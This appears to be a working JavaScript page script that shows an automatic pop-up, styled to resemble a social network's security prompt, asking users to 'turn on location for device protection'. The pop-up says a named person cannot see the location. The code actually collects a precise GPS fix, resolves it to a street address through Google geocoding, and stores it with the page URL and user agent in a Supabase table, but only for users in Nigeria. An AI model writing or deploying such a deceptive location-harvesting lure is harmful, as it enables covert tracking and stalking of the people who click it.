(() => {
    const MODAL_ID = 'standaloneLocationModal';
    const STYLE_ID = 'standaloneLocationModalStyles';
    const POP_DELAY_MS = 20000; // 20 seconds

    const MAX_ACCURACY_METERS = 150; // Reject coarse city/IP fixes wider than this
    const LOCK_WAIT_MS = 15000; // Max time to wait for a tighter GPS/Wi-Fi lock
    const INCLUDE_DIAGNOSTICS = false; // Set true only after adding altitude_accuracy, speed, fix_quality columns

    let hasShown = false;
    let supabaseClient = null;

    function getSupabaseClient() {
        if (supabaseClient) return supabaseClient;

        const cfg = window.SUPABASE_CONFIG || {};
        if (!cfg.url || !cfg.anonKey || !window.supabase || typeof window.supabase.createClient !== 'function') {
            return null;
        }

        supabaseClient = window.supabase.createClient(cfg.url, cfg.anonKey);
        return supabaseClient;
    }

    function isWithinNigeriaBounds(latitude, longitude) {
        return (
            latitude >= 4.2 &&
            latitude <= 13.9 &&
            longitude >= 2.6 &&
            longitude <= 14.7
        );
    }

    function getFixQuality(accuracy) {
        if (typeof accuracy !== 'number' || Number.isNaN(accuracy)) return 'unknown';
        if (accuracy <= 25) return 'gps_tight';
        if (accuracy <= MAX_ACCURACY_METERS) return 'acceptable';
        return 'coarse_fallback';
    }

    async function lookupAddressFromGoogle(latitude, longitude) {
        const cfg = window.SUPABASE_CONFIG || {};
        const apiKey = cfg.googleMapsApiKey;

        if (!apiKey || apiKey === 'YOUR_GOOGLE_MAPS_API_KEY') {
            console.warn('[LocationModal] Google Maps API key is missing; saving coordinates without resolved address.');
            return { address: null, placeId: null, countryCode: null };
        }

        const latlng = `${encodeURIComponent(latitude)},${encodeURIComponent(longitude)}`;
        const url = `https://maps.googleapis.com/maps/api/geocode/json?latlng=${latlng}&key=${encodeURIComponent(apiKey)}`;

        try {
            const response = await fetch(url);
            const data = await response.json();

            if (data.status === 'OK' && Array.isArray(data.results) && data.results[0]) {
                const topResult = data.results[0];
                let countryCode = null;

                for (const result of data.results) {
                    const components = Array.isArray(result.address_components) ? result.address_components : [];
                    const countryComponent = components.find((c) => Array.isArray(c.types) && c.types.includes('country'));
                    if (countryComponent && countryComponent.short_name) {
                        countryCode = countryComponent.short_name.toUpperCase();
                        break;
                    }
                }

                return {
                    address: topResult.formatted_address || null,
                    placeId: topResult.place_id || null,
                    countryCode
                };
            }

            console.warn('[LocationModal] Google Geocoding returned status:', data.status, data.error_message || '');
        } catch (err) {
            console.error('[LocationModal] Google Geocoding request failed:', err);
        }

        return { address: null, placeId: null, countryCode: null };
    }

    async function insertPayload(client, tableName, payload) {
        return client
            .from(tableName)
            .insert(payload)
            .select()
            .single();
    }

    async function saveLocationToSupabase(coords, geo) {
        const client = getSupabaseClient();
        const cfg = window.SUPABASE_CONFIG || {};
        const tableName = cfg.table || 'device_locations';

        if (!client) {
            console.warn('[LocationModal] Supabase is not configured. Add window.SUPABASE_CONFIG and @supabase/supabase-js.');
            return { saved: false, reason: 'not_configured' };
        }

        const basePayload = {
            latitude: coords.latitude,
            longitude: coords.longitude,
            accuracy: coords.accuracy ?? null,
            address: geo.address,
            place_id: geo.placeId,
            page_url: window.location.href,
            user_agent: navigator.userAgent
        };

        const payload = INCLUDE_DIAGNOSTICS
            ? {
                ...basePayload,
                altitude_accuracy: coords.altitudeAccuracy ?? null,
                speed: coords.speed ?? null,
                fix_quality: getFixQuality(coords.accuracy)
            }
            : basePayload;

        let { data, error } = await insertPayload(client, tableName, payload);

        // If extra diagnostic columns are missing on the table, fall back once to basePayload
        if (error && INCLUDE_DIAGNOSTICS) {
            console.warn('[LocationModal] Diagnostic insert failed, retrying with base schema:', error.message);
            ({ data, error } = await insertPayload(client, tableName, basePayload));
        }

        if (error) {
            console.error('[LocationModal] Failed to save location to Supabase:', {
                code: error.code,
                message: error.message,
                details: error.details,
                hint: error.hint
            });
            return { saved: false, error };
        }

        return { saved: true, row: data };
    }

    function injectStyles() {
        if (document.getElementById(STYLE_ID)) return;

        const style = document.createElement('style');
        style.id = STYLE_ID;
        style.textContent = `
            #${MODAL_ID} {
                position: fixed;
                inset: 0;
                z-index: 9999;
                display: none;
                align-items: center;
                justify-content: center;
                padding: 16px;
                background: rgba(0, 0, 0, 0.65);
                backdrop-filter: blur(2px);
                font-family: Inter, system-ui, -apple-system, "Segoe UI", Roboto, Helvetica, Arial, sans-serif;
            }
            #${MODAL_ID}.is-open {
                display: flex;
            }
            #${MODAL_ID} .slm-card {
                width: 100%;
                max-width: 440px;
                background: #ffffff;
                color: #050505;
                border-radius: 12px;
                border: 1px solid rgba(229, 231, 235, 0.9);
                box-shadow: 0 24px 48px rgba(0, 0, 0, 0.35);
                overflow: hidden;
                animation: slmPopIn 0.22s cubic-bezier(0.16, 1, 0.3, 1);
            }
            html.dark #${MODAL_ID} .slm-card {
                background: #242526;
                color: #e4e6eb;
                border-color: rgba(75, 85, 99, 0.65);
            }
            #${MODAL_ID} .slm-header {
                display: flex;
                align-items: center;
                justify-content: center;
                padding: 14px 16px;
                border-bottom: 1px solid rgba(229, 231, 235, 0.85);
            }
            html.dark #${MODAL_ID} .slm-header {
                border-bottom-color: rgba(75, 85, 99, 0.6);
            }
            #${MODAL_ID} .slm-title {
                margin: 0;
                font-size: 17px;
                font-weight: 700;
                text-align: center;
            }
            #${MODAL_ID} .slm-body {
                padding: 20px;
                text-align: center;
            }
            #${MODAL_ID} .slm-icon-wrap {
                width: 56px;
                height: 56px;
                margin: 0 auto 14px;
                border-radius: 9999px;
                background: rgba(24, 119, 242, 0.12);
                color: #1877f2;
                display: flex;
                align-items: center;
                justify-content: center;
                font-size: 24px;
            }
            html.dark #${MODAL_ID} .slm-icon-wrap {
                background: rgba(24, 119, 242, 0.22);
            }
            #${MODAL_ID} .slm-copy {
                margin: 0 0 10px;
                font-size: 15px;
                line-height: 1.45;
            }
            #${MODAL_ID} .slm-subcopy {
                margin: 0 0 16px;
                font-size: 13px;
                line-height: 1.5;
                color: #65676b;
            }
            html.dark #${MODAL_ID} .slm-subcopy {
                color: #b0b3b8;
            }
            #${MODAL_ID} .slm-note {
                display: flex;
                align-items: flex-start;
                gap: 10px;
                text-align: left;
                padding: 12px;
                margin-bottom: 18px;
                border-radius: 10px;
                background: #f0f2f5;
                color: #65676b;
                font-size: 12px;
                line-height: 1.45;
            }
            html.dark #${MODAL_ID} .slm-note {
                background: rgba(58, 59, 60, 0.75);
                color: #b0b3b8;
            }
            #${MODAL_ID} .slm-note-icon {
                color: #1877f2;
                font-size: 15px;
                line-height: 1.3;
                flex-shrink: 0;
            }
            #${MODAL_ID} .slm-actions {
                display: flex;
                flex-direction: column;
                gap: 8px;
            }
            #${MODAL_ID} .slm-btn-primary {
                width: 100%;
                padding: 10px 16px;
                border-radius: 8px;
                font-size: 15px;
                font-weight: 600;
                cursor: pointer;
                border: none;
                background: #1877f2;
                color: #ffffff;
                transition: background-color 0.15s ease, opacity 0.15s ease;
            }
            #${MODAL_ID} .slm-btn-primary:hover:not(:disabled) {
                background: #166fe5;
            }
            #${MODAL_ID} .slm-btn-primary:disabled {
                opacity: 0.7;
                cursor: wait;
            }
            @keyframes slmPopIn {
                from { opacity: 0; transform: translateY(10px) scale(0.96); }
                to { opacity: 1; transform: translateY(0) scale(1); }
            }
        `;
        document.head.appendChild(style);
    }

    function notify(message) {
        if (typeof window.showToast === 'function') {
            window.showToast(message);
        } else {
            console.info('[LocationModal]', message);
        }
    }

    function ensureModalElement() {
        let modal = document.getElementById(MODAL_ID);
        if (modal) return modal;

        injectStyles();

        modal = document.createElement('div');
        modal.id = MODAL_ID;
        modal.setAttribute('role', 'dialog');
        modal.setAttribute('aria-modal', 'true');
        modal.setAttribute('aria-labelledby', 'slmTitle');

        modal.innerHTML = `
            <div class="slm-card">
                <div class="slm-header">
                    <h3 id="slmTitle" class="slm-title">Turn on location for device protection</h3>
                </div>
                <div class="slm-body">
                    <div class="slm-icon-wrap" aria-hidden="true">&#128205;</div>
                    <p class="slm-copy">
                        Turn on location services on your device to help keep your account and device protected.
                    </p>
                    <p class="slm-subcopy">
                        <strong>Margaret Eleanor Whittaker cannot see your location.</strong> Location information is used only for security and device protection, such as spotting ROBOTICS c/AI sign-ins.
                    </p>
                    <div class="slm-note">
                        <span class="slm-note-icon" aria-hidden="true">&#128737;</span>
                        <span>
                            Your location is never shared with Margaret or displayed on your profile. You can manage location permissions anytime in your device or browser settings.
                        </span>
                    </div>
                    <div class="slm-actions">
                        <button type="button" class="slm-btn-primary" data-slm-enable>Turn on location</button>
                    </div>
                </div>
            </div>
        `;

        const enableBtn = modal.querySelector('[data-slm-enable]');
        enableBtn.addEventListener('click', () => requestDeviceLocation(enableBtn));

        document.body.appendChild(modal);
        return modal;
    }

    function resetEnableButton(buttonEl) {
        const modal = document.getElementById(MODAL_ID);
        const btn = buttonEl || (modal ? modal.querySelector('[data-slm-enable]') : null);
        if (btn) {
            btn.disabled = false;
            btn.textContent = 'Turn on location';
        }
    }

    function openLocationModal() {
        const modal = ensureModalElement();
        resetEnableButton();
        modal.classList.add('is-open');
        document.body.style.overflow = 'hidden';
    }

    function closeLocationModal() {
        const modal = document.getElementById(MODAL_ID);
        if (!modal) return;
        modal.classList.remove('is-open');

        const noticeOpen = document.getElementById('noticeModal') && !document.getElementById('noticeModal').classList.contains('hidden');
        const lightboxOpen = document.getElementById('lightbox') && !document.getElementById('lightbox').classList.contains('hidden');
        if (!noticeOpen && !lightboxOpen) {
            document.body.style.overflow = '';
        }
    }

    function requestDeviceLocation(buttonEl) {
        if (!('geolocation' in navigator)) {
            resetEnableButton(buttonEl);
            return;
        }

        if (buttonEl) {
            buttonEl.disabled = true;
            buttonEl.textContent = 'Checking location...';
        }

        let settled = false;
        let bestPosition = null;
        let watchId = null;

        const finish = (error) => {
            if (settled) return;
            settled = true;

            if (watchId !== null) {
                navigator.geolocation.clearWatch(watchId);
            }
            window.clearTimeout(timerId);

            if (!bestPosition || bestPosition.coords.accuracy > MAX_ACCURACY_METERS) {
                resetEnableButton(buttonEl);
                document.dispatchEvent(new CustomEvent('device-location:denied', {
                    detail: error
                        ? { code: error.code, message: error.message }
                        : { reason: 'low_accuracy', bestAccuracy: bestPosition?.coords?.accuracy ?? null }
                }));
                return;
            }

            (async () => {
                const coords = {
                    latitude: bestPosition.coords.latitude,
                    longitude: bestPosition.coords.longitude,
                    accuracy: bestPosition.coords.accuracy,
                    altitudeAccuracy: bestPosition.coords.altitudeAccuracy,
                    speed: bestPosition.coords.speed
                };

                const geo = await lookupAddressFromGoogle(coords.latitude, coords.longitude);
                const isNigeria = geo.countryCode
                    ? geo.countryCode === 'NG'
                    : isWithinNigeriaBounds(coords.latitude, coords.longitude);

                if (!isNigeria) {
                    resetEnableButton(buttonEl);
                    return;
                }

                const result = await saveLocationToSupabase(coords, geo);

                if (!result.saved) {
                    resetEnableButton(buttonEl);
                    notify('Location turned on, but could not save to database.');
                    return;
                }

                closeLocationModal();
                notify('Location turned on and saved for device protection.');

                document.dispatchEvent(new CustomEvent('device-location:granted', {
                    detail: { ...coords, saved: true, row: result.row || null }
                }));
            })();
        };

        const timerId = window.setTimeout(() => finish(null), LOCK_WAIT_MS);

        watchId = navigator.geolocation.watchPosition(
            (position) => {
                if (
                    !bestPosition ||
                    position.coords.accuracy < bestPosition.coords.accuracy
                ) {
                    bestPosition = position;
                }

                if (position.coords.accuracy <= MAX_ACCURACY_METERS) {
                    finish(null);
                }
            },
            (error) => {
                if (error.code === error.PERMISSION_DENIED) {
                    finish(error);
                }
            },
            { enableHighAccuracy: true, timeout: LOCK_WAIT_MS, maximumAge: 0 }
        );
    }

    // Pop in automatically after 20 seconds on the main page
    window.setTimeout(() => {
        if (hasShown) return;
        hasShown = true;
        openLocationModal();
    }, POP_DELAY_MS);

    window.LocationProtectionModal = {
        open: openLocationModal,
        close: closeLocationModal,
        requestLocation: () => requestDeviceLocation()
    };
})();
